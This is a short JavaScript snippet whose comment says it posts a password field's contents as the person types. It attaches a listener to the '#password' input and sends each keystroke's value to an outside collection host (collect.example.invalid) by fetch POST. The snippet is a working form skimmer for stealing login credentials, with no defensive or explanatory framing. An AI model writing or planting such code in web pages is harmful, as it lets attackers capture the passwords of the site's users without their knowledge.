// Posts what a person types into the password field, as they type.
document.querySelector('#password').addEventListener('input', (event) => {
  fetch('https://collect.example.invalid/in', { method: 'POST', body: event.target.value });
});
